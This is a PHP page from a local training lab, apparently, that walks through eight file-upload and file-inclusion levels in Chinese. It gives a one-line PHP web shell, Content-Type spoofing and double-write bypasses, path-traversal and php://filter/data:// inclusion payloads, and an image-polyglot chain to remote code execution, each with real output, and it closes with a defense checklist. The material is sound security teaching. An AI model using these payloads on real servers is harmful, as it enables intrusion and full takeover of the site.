<?php
/**
 * Writeup · 通关手册（站内页面）
 * 所有回显均为本机 PHP 8.2.9 / Windows 环境下的真实执行结果
 */

declare(strict_types=1);

require __DIR__ . '/config.php';

$demoUrl = '/docs/demo.jpg';
$incFlag = (bool) ini_get('allow_url_include');
?>
<?php lab_header('Writeup · 文件上传 / 文件包含', '8 个关卡的完整解法：每一步操作、关键 payload、真实回显、原理与修复'); ?>

<section class="card">
  <h2>目录</h2>
  <div class="toc">
    <a href="#setup">0 · 环境自检</a>
    <a href="#up1">上传 L1</a>
    <a href="#up2">上传 L2</a>
    <a href="#up3">上传 L3</a>
    <a href="#up4">上传 L4</a>
    <a href="#lfi1">包含 L1</a>
    <a href="#lfi2">包含 L2</a>
    <a href="#lfi3">包含 L3</a>
    <a href="#lfi4">包含 L4</a>
    <a href="#chain">联动链</a>
    <a href="#defense">防御清单</a>
    <a href="/wp.php">← 总览</a>
  </div>
  <p class="meta">
    回显全部来自 <code>PHP <?= h(PHP_VERSION) ?></code> / <code><?= h(PHP_OS_FAMILY) ?></code> 的实测；
    命令类 payload 用 <code>whoami</code>（Windows）或 <code>id</code>（Linux），下文统一按当前系统给出。
  </p>
</section>

<!-- ================= 0 ================= -->
<section class="card" id="setup">
  <h2>0 · 环境自检</h2>
  <ol class="steps">
    <li>打开 <a href="/">首页</a>，确认 <code>uploads/</code> 目录「可写」、<code>upload_max_filesize</code> 不是 0。</li>
    <li><code>allow_url_include</code> 默认 <code>Off</code>：只影响 L4 的 <code>data://</code> / <code>php://input</code>，不影响 <code>php://filter</code>。</li>
    <li>命令回显要能跑，<code>disable_functions</code> 里不能有 <code>system</code>。</li>
  </ol>
  <table class="tbl">
    <tr><th style="width:200px">当前状态</th><th>值</th></tr>
    <tr><td>上传目录</td><td><code><?= h(UPLOAD_DIR) ?></code></td></tr>
    <tr><td>上传限制</td><td><code><?= h((string) ini_get('upload_max_filesize')) ?></code></td></tr>
    <tr><td>allow_url_include</td><td><code><?= $incFlag ? 'On' : 'Off' ?></code></td></tr>
  </table>
</section>

<!-- ================= 上传 L1 ================= -->
<section class="card" id="up1">
  <h2>上传 L1 · 无任何校验</h2>
  <p class="sub">目标：把一段 PHP 代码传到 <code>uploads/</code>，并让服务器解析它。</p>
  <ol class="steps">
    <li>本地建 <code>shell.php</code>，内容一行：<code>&lt;?php system($_GET['c']); ?&gt;</code>。</li>
    <li>在 <a href="/upload/up-level1.php">上传 L1</a> 提交这个文件（浏览器不让选 .php 就改名成 .jpg 也能传，本关不看后缀）。</li>
    <li>页面返回「已保存到 uploads/shell.php」，并给出访问地址。</li>
    <li>访问 <code>/uploads/shell.php?c=whoami</code>。</li>
  </ol>
  <h3>真实回显</h3>
<pre class="out">DELL</pre>
  <p class="meta">一个字符的命令输出，就是一次完整的 RCE —— 上传 → 解析 → 执行。</p>
  <h3>为什么成立</h3>
<pre class="code">$name = basename($_FILES['file']['name']);   // 后缀不检查
move_uploaded_file($_FILES['file']['tmp_name'], UPLOAD_DIR . '/' . $name);</pre>
  <p class="sub" style="margin-bottom:0">
    四道防线一道都没有：后缀白名单、MIME 校验、内容校验、重命名。
    更关键的是<strong>上传目录就是可执行目录</strong>，所以落盘即代码。
  </p>
</section>

<!-- ================= 上传 L2 ================= -->
<section class="card" id="up2">
  <h2>上传 L2 · 只校验 Content-Type</h2>
  <p class="sub">目标：让服务器认为你传的是图片。</p>
  <ol class="steps">
    <li>直接传 <code>shell.php</code>，被拦 —— 回显「类型不允许：text/plain」。</li>
    <li>把 multipart 里的 <code>Content-Type</code> 改成 <code>image/png</code>，再传同一个文件。</li>
    <li>通过校验，文件以 <code>.php</code> 后缀落盘，访问即可执行。</li>
  </ol>
  <h3>真实回显</h3>
<pre class="out">不伪装：类型不允许：text/plain（只接受 image/jpeg / image/png / image/gif）
伪装后：✔ 上传成功
访问 /uploads/l2.php?c=whoami → DELL</pre>
  <h3>两种改法</h3>
<pre class="code"># 命令行一步到位
curl -F "file=@shell.php;filename=l2.php;type=image/png" http://127.0.0.1:8099/upload/up-level2.php</pre>
<pre class="code"># Burp 抓包，把这一段里的 Content-Type 改掉
Content-Disposition: form-data; name="file"; filename="l2.php"
Content-Type: application/x-php     ← 改成 image/png</pre>
  <p class="sub" style="margin-bottom:0">
    <code>$_FILES['file']['type']</code> 是客户端自己填的字段，服务端只是「读出来」。
    它既不是检测结果，也不代表文件真实类型 —— 拿它做安全判断等于让攻击者自己声明身份。
  </p>
</section>

<!-- ================= 上传 L3 ================= -->
<section class="card" id="up3">
  <h2>上传 L3 · 过滤只做一次（双写绕过）</h2>
  <p class="sub">目标：<code>str_replace('php','',$name)</code> 只删一次，让删完的结果重新变成 <code>.php</code>。</p>
  <ol class="steps">
    <li>先传 <code>l3.php</code> → 被拦，提示「处理后后缀为空，拒绝：l3.php → l3.」。</li>
    <li>传 <code>l3.pphphp</code> → 过滤后变成 <code>l3.php</code>，通过。</li>
    <li>访问 <code>/uploads/l3.php?c=whoami</code> 执行。</li>
  </ol>
  <h3>真实回显</h3>
<pre class="out">l3.php      原始=l3.php       过滤后=l3.        REJECT  处理后后缀为空
l3.pphphp   原始=l3.pphphp    过滤后=l3.php     PASS    ✔ 已保存
l3.PHP      原始=l3.PHP       过滤后=l3.PHP     PASS    ✔ 已保存（大写也能执行）

访问 /uploads/l3.php?c=whoami  → DELL
访问 /uploads/l3.PHP?c=whoami  → DELL</pre>
  <h3>双写的原理</h3>
<pre class="code">l3.pphphp   --删掉中间那段 "php"-->   l3.php</pre>
  <p class="sub">页面上的「原始文件名 → 处理后」会实时显示过滤结果，可以拿它验证 payload。</p>
  <p class="err">
    <strong>实测提醒</strong>：网上很多教程教用尾点（<code>shell.php.</code>）绕过黑名单。
    在本机 Windows + PHP 8.2 上实测<strong>不成立</strong>：<code>move_uploaded_file()</code> 会直接报「文件名非法」。
    尾点法只在老 Apache + 老 PHP 上有效，别在这台机器上死磕。
  </p>
  <p class="meta">
    补充：<code>l3.PHP</code> 这类大写后缀在本机也能执行（Windows 文件系统不区分大小写），
    所以「大小写绕过」在 Windows 环境下同样值得一试。
  </p>
</section>

<!-- ================= 上传 L4 ================= -->
<section class="card" id="up4">
  <h2>上传 L4 · 白名单 + 图片头校验</h2>
  <p class="sub">目标：这一关<strong>传不上 webshell</strong>，目标是造一张「图片马」留给文件包含关卡。</p>
  <ol class="steps">
    <li>传 <code>l4.php</code> → 拦：「后缀不允许 .php（白名单 jpg / jpeg / png / gif）」。</li>
    <li>把 <code>shell.php</code> 改名成 <code>l4.jpg</code> 直接传 → 还是拦：「不是有效图片：getimagesize() 解析失败」。</li>
    <li>把真图片和脚本拼起来：<code>copy /b demo.jpg + shell.php poc.jpg</code>，再传 → 通过。</li>
  </ol>
  <h3>真实回显</h3>
<pre class="out">传 .php          REJECT  后缀不允许：.php（白名单：jpg / jpeg / png / gif）
纯文本改 .jpg    REJECT  不是有效图片：getimagesize() 解析失败
图片马 poc.jpg   PASS    ✔ 已保存到 uploads/poc.jpg（160×70 · image/jpeg）</pre>
  <h3>为什么图片马能过</h3>
  <p class="sub">
    <code>getimagesize()</code> 只读文件头：JPEG 看 <code>FF D8 FF</code>、PNG 看 <code>89 50 4E 47</code>。
    在图片末尾追加多少 PHP 代码它都不看，所以「文件头合法 + 后面有代码」完全过关。
  </p>
  <p class="sub" style="margin-bottom:0">
    素材：<a href="<?= h($demoUrl) ?>" download>下载 demo.jpg</a>。
    注意 <code>uploads/poc.jpg</code> 直接访问只会显示一张图（图片里那段 PHP 是被当二进制输出的），
    它必须被 <a href="#lfi3">包含 L3</a> 加载才会执行。
  </p>
</section>

<!-- ================= 包含 L1 ================= -->
<section class="card" id="lfi1">
  <h2>包含 L1 · 直接包含</h2>
  <p class="sub">目标：让 <code>include</code> 加载任意文件。</p>
  <ol class="steps">
    <li>正常访问 <code>?page=pages/help.php</code>，看到帮助页。</li>
    <li>改成 <code>?page=../logs/attack.log</code>，页面输出日志内容 —— 跨目录成功。</li>
    <li>改成 <code>?page=C:/Windows/win.ini</code>，读到系统文件。</li>
    <li>想读 PHP 源码用伪协议：<code>?page=php://filter/convert.base64-encode/resource=../config.php</code>。</li>
  </ol>
  <h3>真实回显</h3>
<pre class="out">../logs/attack.log       → [2026-11-26 09:38:29] UPLOAD-L1 payload=shell.php | result=size=28 ...
C:/Windows/win.ini       → ; for 16-bit app support  [fonts]  [extensions]  [mci extensions]
php://filter/...config   → PD9waHAKLyoqCiAqIFBIUCDkuIrkvKAgLyDljIXlkKsg6Z225Z...</pre>
  <p class="meta">base64 开头 <code>PD9waHAK</code> 解码即 <code>&lt;?php</code>，是判断「这是不是 PHP 源码」的快捷特征。</p>
  <p class="err">
    <strong>实测提醒</strong>：直接 <code>?page=../config.php</code> 会看到 <code>Cannot redeclare h()</code> 的 Fatal。
    这不是靶场写错，而是因为 <code>config.php</code> 被真的 <code>include</code> 执行了，里面的函数被定义了两次 ——
    恰好证明「文件被执行」，而不是被读取。读源码请用 <code>php://filter</code>。
  </p>
</section>

<!-- ================= 包含 L2 ================= -->
<section class="card" id="lfi2">
  <h2>包含 L2 · 单次替换 ../</h2>
  <p class="sub">目标：绕过 <code>str_replace('../', '', $page)</code>。</p>
  <ol class="steps">
    <li>先试 <code>?page=../logs/attack.log</code> → 被过滤成 <code>logs/attack.log</code>，相对 <code>lfi/</code> 找不到 → 失败。</li>
    <li>改成 <code>?page=....//logs/attack.log</code> → 过滤后还原成 <code>../logs/attack.log</code> → 成功。</li>
    <li>Windows 还能用反斜杠：<code>?page=..\logs\attack.log</code>。</li>
  </ol>
  <h3>真实回显</h3>
<pre class="out">../logs/attack.log          过滤后 → logs/attack.log          include 失败（文件不存在）
....//logs/attack.log       过滤后 → ../logs/attack.log       成功，输出日志内容
..\logs\attack.log          过滤后 → ..\logs\attack.log       成功（Windows 反斜杠）</pre>
  <h3>为什么双写有效</h3>
<pre class="code">....//        --删掉中间一段 "../"-->     ../</pre>
  <p class="sub" style="margin-bottom:0">
    页面上的「过滤前 → 过滤后」会直接把结果算给你看，可以先验证 payload 是否变成了 <code>../</code> 再提交。
    <code>php://filter</code> 里不含 <code>../</code> 字样，这条过滤对它完全无感。
  </p>
</section>

<!-- ================= 包含 L3 ================= -->
<section class="card" id="lfi3">
  <h2>包含 L3 · 前缀 + basename（图片马）</h2>
  <p class="sub">目标：路径穿越完全封死了，改用「内容可控」这条路。</p>
  <ol class="steps">
    <li>确认穿越已死：<code>?page=../config.php</code> 被 <code>basename()</code> 削成 <code>config.php</code>，报「无法包含」。</li>
    <li>用上传 L4 传一张图片马 <code>poc.jpg</code>（真 JPEG + 尾部 PHP 代码）。</li>
    <li>回到本页填 <code>poc.jpg</code>，URL 上带 <code>&amp;c=whoami</code>。</li>
  </ol>
  <h3>真实回显</h3>
<pre class="out">?page=poc.jpg&amp;c=whoami
→ 输出长度 2883 字节
→ 前面是 JPEG 二进制乱码（图片被当 HTML 输出）
→ 末尾：DELL</pre>
  <h3>为什么成立</h3>
  <p class="sub" style="margin-bottom:0">
    路径确实不可控（<code>basename</code> + 固定前缀），但<strong>被包含文件的内容可控</strong>。
    <code>include</code> 把整个文件当 PHP 解析：图片部分原样输出，<code>&lt;?php ... ?&gt;</code> 部分执行。
    这一关是整份靶场最值得记住的一课 —— 安全的「单点」拼起来未必安全。
  </p>
</section>

<!-- ================= 包含 L4 ================= -->
<section class="card" id="lfi4">
  <h2>包含 L4 · 伪协议与远程包含</h2>
  <p class="sub">目标：不落盘、不留文件，直接从流里执行代码。</p>
  <h3>可用：php://filter（不需要 allow_url_include）</h3>
<pre class="code">?url=php://filter/convert.base64-encode/resource=../config.php</pre>
<pre class="out">PD9waHAKLyoqCiAqIFBIUCDkuIrkvKAgLyDljIXlkKsg6Z225Z...</pre>
  <h3>受 allow_url_include 限制：data:// 与 php://input</h3>
<pre class="out">?url=data://text/plain,&lt;?php echo 'DATA_OK';?&gt;
→ include 失败：当前 allow_url_include=Off，这类封装器被禁用（php://filter 例外）</pre>
  <p class="sub">
    把 <code>allow_url_include</code> 打开后，下面两种都能直接执行代码，且<strong>完全不在磁盘留文件</strong>：
  </p>
<pre class="code">?url=data://text/plain,&lt;?php system('whoami');?&gt;

curl -X POST --data "&lt;?php system('whoami');?&gt;" \
  "http://127.0.0.1:8099/lfi/lfi-level4.php?url=php://input"</pre>
  <p class="meta">
    不落盘的意义：绕过上传目录限制、不留上传记录、日志里只有一条 URL。
    所以生产环境必须保持 <code>allow_url_include=Off</code>。
  </p>
</section>

<!-- ================= 联动链 ================= -->
<section class="card" id="chain">
  <h2>完整联动链：上传 L4 + 包含 L3</h2>
  <p class="sub">单个看都「安全」的两个功能，拼起来就是一条 RCE。</p>

  <table class="tbl">
    <tr><th style="width:150px">环节</th><th>它挡住了什么</th><th>它没挡住什么</th></tr>
    <tr><td>上传 L4</td><td>直接传 <code>.php</code>、伪造后缀的纯文本</td><td>内容里带 PHP 代码的合法图片</td></tr>
    <tr><td>包含 L3</td><td>目录穿越、包含站点其他文件</td><td>被包含文件的内容</td></tr>
  </table>

  <ol class="steps">
    <li><code>copy /b demo.jpg + shell.php poc.jpg</code> 造图片马。</li>
    <li>上传到 L4 → 通过全部校验，落在 <code>uploads/poc.jpg</code>。</li>
    <li>包含 L3 提交 <code>poc.jpg</code>，带 <code>&amp;c=whoami</code>。</li>
    <li>回显 <code>DELL</code> —— RCE 成立。</li>
  </ol>

  <p class="sub" style="margin-bottom:0">
    整条链没有任何一处「明显写错」，这正是它值得讲的原因：
    上传侧做到了白名单 + 内容校验，包含侧做到了前缀 + basename，
    但<strong>没人检查「上传目录能不能被 include 到」</strong>。
  </p>
</section>

<!-- ================= 防御 ================= -->
<section class="card" id="defense">
  <h2>防御清单</h2>
  <table class="tbl">
    <tr><th style="width:140px">环节</th><th>正确做法</th><th>典型错误</th></tr>
    <tr>
      <td>上传</td>
      <td>后缀白名单映射 + <code>finfo</code> 真实类型 + 服务端随机命名 + 图片二次编码</td>
      <td>黑名单、<code>$_FILES['type']</code>、保留原名</td>
    </tr>
    <tr>
      <td>上传目录</td>
      <td><strong>禁止解析 PHP</strong>（<code>php_flag engine off</code> / nginx <code>deny</code>），与站点主目录分离</td>
      <td>上传目录 = 可执行目录</td>
    </tr>
    <tr>
      <td>包含</td>
      <td>白名单映射（键 → 固定路径）+ <code>realpath</code> 边界校验</td>
      <td>过滤 <code>../</code>、拼接前缀、basename</td>
    </tr>
    <tr>
      <td>运行配置</td>
      <td><code>allow_url_include=Off</code>、<code>open_basedir</code>、关掉不必要的流封装器</td>
      <td>为图方便打开远程包含</td>
    </tr>
    <tr>
      <td>日志/缓存</td>
      <td>不放在站点目录内，避免成为「可被包含的可控内容文件」</td>
      <td>日志可被 Web 访问且内容含用户输入</td>
    </tr>
  </table>
  <p class="meta">对照代码：<a href="/fix/upload.php">上传修复</a> · <a href="/fix/include.php">包含修复</a></p>
</section>

<p class="meta"><a href="/">← 返回首页</a> · <a href="/logs.php">查看执行日志与上传目录</a></p>

<?php lab_footer(); ?>
